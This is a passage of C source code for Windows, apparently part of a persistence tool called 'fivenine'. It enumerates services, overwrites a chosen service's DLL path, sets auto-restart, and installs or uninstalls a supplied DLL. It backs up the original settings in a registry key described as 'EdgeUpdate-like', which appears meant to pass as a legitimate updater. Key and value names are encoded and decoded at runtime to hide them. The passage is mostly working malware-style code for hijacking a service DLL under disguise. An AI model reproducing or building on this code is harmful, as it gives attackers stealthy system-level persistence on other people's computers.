    SC_HANDLE service = fvn_win_apis()->open_service_a((SC_HANDLE)scm, name, SERVICE_QUERY_STATUS);
    if (service == NULL) {
        return false;
    }

    SERVICE_STATUS status = {0};
    const BOOL ok = fvn_win_apis()->query_service_status(service, &status);
    if (ok != 0) {
        *state_out = (uint32_t)status.dwCurrentState;
    }
    fvn_win_apis()->close_service_handle(service);
    return ok != 0;
}

/* Backup lives in an EdgeUpdate-like key readable by admin and SYSTEM. */
static bool fvn_win_backup_save(const fvn_candidate_s *candidate) {
    if (candidate == NULL) {
        return false;
    }

    char v_backup_key[96] = {0};
    char v_svc_name[16] = {0};
    char v_orig_start[16] = {0};
    char v_orig_dll[16] = {0};
    if (!fvn_win_decode(v_backup_key, sizeof(v_backup_key), FVN_E_BACKUP_KEY,
                        sizeof(FVN_E_BACKUP_KEY)) ||
        !fvn_win_decode(v_svc_name, sizeof(v_svc_name), FVN_E_SVC_NAME, sizeof(FVN_E_SVC_NAME)) ||
        !fvn_win_decode(v_orig_start, sizeof(v_orig_start), FVN_E_ORIG_START,
                        sizeof(FVN_E_ORIG_START)) ||
        !fvn_win_decode(v_orig_dll, sizeof(v_orig_dll), FVN_E_ORIG_DLL, sizeof(FVN_E_ORIG_DLL))) {
        return false;
    }

    HKEY key = NULL;
    if (fvn_win_apis()->reg_create_key_ex_a(HKEY_LOCAL_MACHINE, v_backup_key, 0, NULL, 0,
                                            KEY_SET_VALUE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }

    bool ok = fvn_win_reg_set_string(key, v_svc_name, candidate->name, FVN_REG_SZ);
    if (ok) {
        const DWORD start = (DWORD)candidate->start_type;
        ok = fvn_win_apis()->reg_set_value_ex_a(key, v_orig_start, 0, REG_DWORD,
                                                (const BYTE *)&start,
                                                sizeof(start)) == ERROR_SUCCESS;
    }
    if (ok) {
        ok = fvn_win_reg_set_string(key, v_orig_dll, candidate->dll, candidate->dll_type);
    }

    fvn_win_apis()->reg_close_key(key);
    return ok;
}

static bool fvn_win_backup_load(char *service_out, size_t service_len, char *dll_out,
                                size_t dll_len, uint32_t *start_out, uint32_t *type_out) {
    if (service_out == NULL || dll_out == NULL || start_out == NULL || type_out == NULL ||
        service_len == 0U || dll_len == 0U) {
        return false;
    }

    char v_backup_key[96] = {0};
    char v_svc_name[16] = {0};
    char v_orig_start[16] = {0};
    char v_orig_dll[16] = {0};
    if (!fvn_win_decode(v_backup_key, sizeof(v_backup_key), FVN_E_BACKUP_KEY,
                        sizeof(FVN_E_BACKUP_KEY)) ||
        !fvn_win_decode(v_svc_name, sizeof(v_svc_name), FVN_E_SVC_NAME, sizeof(FVN_E_SVC_NAME)) ||
        !fvn_win_decode(v_orig_start, sizeof(v_orig_start), FVN_E_ORIG_START,
                        sizeof(FVN_E_ORIG_START)) ||
        !fvn_win_decode(v_orig_dll, sizeof(v_orig_dll), FVN_E_ORIG_DLL, sizeof(FVN_E_ORIG_DLL))) {
        return false;
    }

    HKEY key = NULL;
    if (fvn_win_apis()->reg_open_key_ex_a(HKEY_LOCAL_MACHINE, v_backup_key, 0,
                                          KEY_QUERY_VALUE, &key) != ERROR_SUCCESS) {
        return false;
    }

    bool ok = fvn_win_reg_get_string(key, v_svc_name, service_out, service_len, NULL);
    if (ok) {
        ok = fvn_win_reg_get_string(key, v_orig_dll, dll_out, dll_len, type_out);
    }
    if (ok) {
        DWORD start = 0;
        DWORD size = (DWORD)sizeof(start);
        ok = fvn_win_apis()->reg_query_value_ex_a(key, v_orig_start, NULL, NULL,
                                                  (LPBYTE)&start, &size) == ERROR_SUCCESS;
        if (ok) {
            *start_out = (uint32_t)start;
        }
    }

    fvn_win_apis()->reg_close_key(key);
    return ok;
}

static bool fvn_win_backup_delete(void) {
    char v_backup_key[96] = {0};
    if (!fvn_win_decode(v_backup_key, sizeof(v_backup_key), FVN_E_BACKUP_KEY,
                        sizeof(FVN_E_BACKUP_KEY))) {
        return false;
    }
    const LONG result = fvn_win_apis()->reg_delete_key_a(HKEY_LOCAL_MACHINE, v_backup_key);
    return result == ERROR_SUCCESS || result == ERROR_FILE_NOT_FOUND;
}

static uint32_t fvn_win_last_error(void) {
    return (uint32_t)GetLastError();
}

static void fvn_win_sleep_ms(uint32_t ms) {
    Sleep((DWORD)ms);
}

static const fvn_os_ops_s fvn_real_os_ops = {
    .is_elevated = fvn_win_is_elevated,
    .scm_open = fvn_win_scm_open,
    .scm_close = fvn_win_scm_close,
    .enum_services = fvn_win_enum_services,
    .query_config = fvn_win_query_config,
    .service_read_dll = fvn_win_service_read_dll,
    .service_write_dll = fvn_win_service_write_dll,
    .set_start_type = fvn_win_set_start_type,
    .set_failure_restart = fvn_win_set_failure_restart,
    .start_service = fvn_win_start_service,
    .stop_service = fvn_win_stop_service,
    .query_status = fvn_win_query_status,
    .backup_save = fvn_win_backup_save,
    .backup_load = fvn_win_backup_load,
    .backup_delete = fvn_win_backup_delete,
    .last_error = fvn_win_last_error,
    .sleep_ms = fvn_win_sleep_ms,
};

bool fivenine_has_elevated_rights(void) {
    return fvn_win_is_elevated();
}

fivenine_status_e fivenine_svc_install(const char *dll_path, char *info_out, size_t info_len) {
    return fivenine_svc_install_ops(&fvn_real_os_ops, dll_path, info_out, info_len);
}

fivenine_status_e fivenine_svc_uninstall(char *info_out, size_t info_len) {
    return fivenine_svc_uninstall_ops(&fvn_real_os_ops, info_out, info_len);
}
